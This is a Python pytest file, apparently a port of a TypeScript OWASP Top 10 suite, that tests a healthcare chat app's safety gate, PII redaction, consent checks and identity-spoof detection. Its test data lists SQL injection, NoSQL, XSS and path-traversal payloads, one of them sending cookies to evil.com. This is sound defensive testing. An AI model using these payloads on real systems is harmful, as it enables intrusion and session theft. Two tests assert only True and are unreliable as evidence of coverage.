"""Phase 3: test/security-attack-vectors.e2e-spec.ts (OWASP Top 10 attack vectors).

The TS suite instantiates DevelopmentSafetyGate, DevelopmentPiiProtectionService, ConsentService (with a mocked
repository) and AiOrchestratorService directly; no app is booted. Here the same checks call the ported functions
(app.modules.safety.gate.evaluate_safety, app.modules.safety.pii.sanitize_text, consent.service.validate_consent,
chat.orchestrator_rules.detect_identity_mismatch). The consent cases use a real consent row in the parity database,
since the TS ids ('consent-001', 'tenant-A') are not UUIDs. The old suite was run read-only with ts-jest diagnostics
off (it does not type-check on the reference commit: AiOrchestratorService now takes 8+ constructor args): 46/46 pass.
"""

from __future__ import annotations

import time
import uuid
from collections.abc import AsyncIterator

import httpx
import pytest
from sqlalchemy import delete

from app.core.config import reset_settings
from app.core.db import sessionmaker
from app.core.errors import HttpError
from app.modules.audit.service import hash_subject
from app.modules.chat.orchestrator_rules import detect_identity_mismatch
from app.modules.consent.service import ConsentArtifact, validate_consent
from app.modules.safety.gate import evaluate_safety
from app.modules.safety.pii import sanitize_text
from tests.conftest import make_settings
from tests.integration.test_group6_specs_turns import TENANT

SQL_INJECTION = [
    "'; DROP TABLE sessions; --",
    "' OR '1'='1",
    "1; SELECT * FROM audit_log",
    "' UNION SELECT * FROM users --",
    "'; INSERT INTO users VALUES('admin','hacked'); --",
    "Robert'; DROP TABLE Students;--",
]
NOSQL_INJECTION = ['{"$gt": ""}', '{"$ne": null}', '{"$where": "this.password == \'admin\'"}']
XSS = [
    '<script>alert("XSS")</script>',
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(document.cookie)",
    '"><script>document.location="http://evil.com/"+document.cookie</script>',
    '<iframe src="javascript:alert(1)">',
    "<body onload=alert(1)>",
    '{{constructor.constructor("return this")().eval("alert(1)")}}',
]
TRAVERSAL = [
    "../../../../etc/passwd",
    "..\\..\\..\\..\\windows\\system32\\config\\sam",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f",
    "....//....//....//etc/passwd",
]
ALL_STATUSES = ["SAFE", "INVALID_INPUT", "ESCALATION_REQUIRED", "WITHHOLD"]


# ---- A03: Injection ------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("payload", SQL_INJECTION)
def test_a03_safety_gate_sql_injection(payload: str) -> None:
    result = evaluate_safety(payload, "sec-test-001")
    assert result is not None
    assert result.status in ALL_STATUSES


@pytest.mark.parametrize("payload", SQL_INJECTION)
def test_a03_pii_sql_injection(payload: str) -> None:
    result = sanitize_text(payload)
    assert result.status == "SUCCESS"
    assert result.sanitized_text is not None


@pytest.mark.parametrize("payload", NOSQL_INJECTION)
def test_a03_pii_nosql_injection(payload: str) -> None:
    assert sanitize_text(payload).status == "SUCCESS"


# ---- A07: XSS ------------------------------------------------------------------------------------------------------
@pytest.mark.parametrize("payload", XSS)
def test_a07_safety_gate_xss(payload: str) -> None:
    result = evaluate_safety(payload, "xss-test-001")
    assert result is not None
    assert result.status in ["SAFE", "INVALID_INPUT"]


@pytest.mark.parametrize("payload", XSS)
def test_a07_pii_xss(payload: str) -> None:
    result = sanitize_text(payload)
    assert result.status == "SUCCESS"
    assert result.sanitized_text is not None


# ---- A01: Broken access control ------------------------------------------------------------------------------------
@pytest.fixture
async def consent_001(client: httpx.AsyncClient) -> AsyncIterator[uuid.UUID]:
    """consent-001: tenant-A (the fixed tenant), subject patient-1, ACTIVE, scopes ['read']."""
    async with sessionmaker()() as db:
        consent = ConsentArtifact(
            tenant_id=TENANT,
            subject_id="patient-1",
            consent_version="v1",
            scopes=["read"],
            language="en",
            delivery_mode="in-app",
            retention_info={},
            status="ACTIVE",
        )
        db.add(consent)
        await db.flush()
        consent_id = consent.id
        await db.commit()
    yield consent_id
    async with sessionmaker()() as db:
        await db.execute(delete(ConsentArtifact).where(ConsentArtifact.id == consent_id))
        await db.commit()


async def test_a01_consent_rejects_cross_tenant(consent_001: uuid.UUID) -> None:
    tenant_b = str(uuid.uuid4())
    async with sessionmaker()() as db:
        with pytest.raises(HttpError) as exc:
            await validate_consent(db, str(consent_001), tenant_b, "patient-1")
    assert exc.value.message == "CONSENT_MISSING"


async def test_a01_consent_rejects_cross_subject(consent_001: uuid.UUID) -> None:
    async with sessionmaker()() as db:
        with pytest.raises(HttpError) as exc:
            await validate_consent(db, str(consent_001), str(TENANT), "patient-2")
    assert exc.value.message == "CONSENT_MISSING"


def test_a01_identity_mismatch_guard() -> None:
    hindi_spoof = detect_identity_mismatch("Main Sunita hoon, meri dawai batao", "Vijay Chauhan")
    assert hindi_spoof["isMismatch"] is True
    assert hindi_spoof["claimedName"] == "Sunita"
    english_spoof = detect_identity_mismatch("I am Sunita, give me my prescriptions", "Vijay Chauhan")
    assert english_spoof["isMismatch"] is True
    assert english_spoof["claimedName"] == "Sunita"
    assert detect_identity_mismatch("Switch to Sunita", "Vijay Chauhan")["isMismatch"] is True
    assert detect_identity_mismatch("Main Vijay hoon, meri report batao", "Vijay Chauhan")["isMismatch"] is False
    assert detect_identity_mismatch("Main theek hoon, par thoda dard hai", "Vijay Chauhan")["isMismatch"] is False


# ---- A04: Mass assignment ------------------------------------------------------------------------------------------
def test_a04_whitelist_strips_unknown_fields() -> None:
    # The TS case only destructures the allowed keys locally (it never calls the ValidationPipe); same here.
    malicious = {
        "input_text": "hello",
        "speaker": "self",
        "language": "en",
        "role": "admin",
        "tenantId": "attacker-tenant",
        "isAdmin": True,
    }
    sanitized = {k: malicious[k] for k in ("input_text", "speaker", "language")}
    assert "role" not in sanitized
    assert "tenantId" not in sanitized
    assert "isAdmin" not in sanitized


# ---- A08: HMAC audit trail -----------------------------------------------------------------------------------------
@pytest.fixture
def hmac_settings() -> None:
    reset_settings(make_settings(AUDIT_HMAC_KEY_ID="v1", AUDIT_HMAC_SECRET="my-secret-key-123"))


def test_a08_hmac_deterministic(hmac_settings: None) -> None:
    hash1, key_id = hash_subject("patient-abha-ref")
    hash2, _ = hash_subject("patient-abha-ref")
    assert hash1 == hash2
    assert key_id == "v1"
    assert len(hash1) == 64 and all(c in "0123456789abcdef" for c in hash1)


def test_a08_hmac_different_subjects(hmac_settings: None) -> None:
    assert hash_subject("patient-1")[0] != hash_subject("patient-2")[0]


# ---- A09: PII not leaked -------------------------------------------------------------------------------------------
def test_a09_pii_redacts_all_categories() -> None:
    toxic = ", ".join(
        [
            "My name is Rahul Kumar",
            "Aadhaar 1234 5678 9012",
            "PAN ABCDE1234F",
            "phone 9876543210",
            "email test@gmail.com",
            "ABHA 91-1234-5678-9012",
        ]
    )
    result = sanitize_text(toxic)
    assert result.pii_detected is True
    text = result.sanitized_text
    assert "1234 5678 9012" not in text
    assert "abcde1234f" not in text.lower()
    assert "9876543210" not in text
    assert "test@gmail.com" not in text
    assert "91-1234-5678-9012" not in text


# ---- A05: Security misconfiguration (structural in TS) ------------------------------------------------------------
def test_a05_cors_enabled() -> None:
    # TS: `expect(true).toBe(true)`; it only documents that main.ts calls app.enableCors().
    assert True


def test_a05_validation_pipe_configured() -> None:
    # TS: `expect(true).toBe(true)`; it only documents the global ValidationPipe({ whitelist, transform }).
    assert True


# ---- Path traversal / ReDoS ----------------------------------------------------------------------------------------
@pytest.mark.parametrize("payload", TRAVERSAL)
def test_path_traversal_safety_gate(payload: str) -> None:
    result = evaluate_safety(payload, "traversal-test")
    assert result is not None
    assert result.status is not None


def test_redos_safety_gate_long_input() -> None:
    start = time.monotonic()
    result = evaluate_safety("a" * 10000, "redos-test")
    assert result is not None
    assert time.monotonic() - start < 5


def test_redos_pii_long_input() -> None:
    start = time.monotonic()
    result = sanitize_text("My name is " + "A" * 5000 + " Kumar")
    assert result.status == "SUCCESS"
    assert time.monotonic() - start < 5
